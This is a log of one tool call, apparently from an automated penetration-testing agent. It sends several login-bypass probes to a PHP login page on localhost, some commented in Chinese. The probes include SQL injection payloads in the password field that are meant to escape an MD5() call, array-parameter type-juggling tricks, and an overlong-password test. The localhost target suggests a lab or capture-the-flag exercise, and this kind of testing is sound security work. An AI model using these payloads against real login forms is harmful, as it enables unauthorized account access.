# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"pw_inject_paren_or","params":{"form":{"password":"x')||1#","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"password 字段在 MD5() 内闭合括号+注释绕过","tool_name":"do_http_request"},{"identifier":"pw_inject_or","params":{"form":{"password":"x'||1#","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"password 字段无条件或绕过","tool_name":"do_http_request"},{"identifier":"pw_array","params":{"form":{"password[]":"x","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"数组型参数触发 PHP 类型异常/松散比较","tool_name":"do_http_request"},{"identifier":"username_array","params":{"form":{"password":"x","username[]":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"username 数组型参数","tool_name":"do_http_request"},{"identifier":"big_pw_overflow","params":{"form":{"password":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","username":"admin"},"method":"POST","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"reason":"超长密码测试 bcrypt/md5 截断或异常","tool_name":"do_http_request"}],"identifier":"login_password_field_probes"}
```

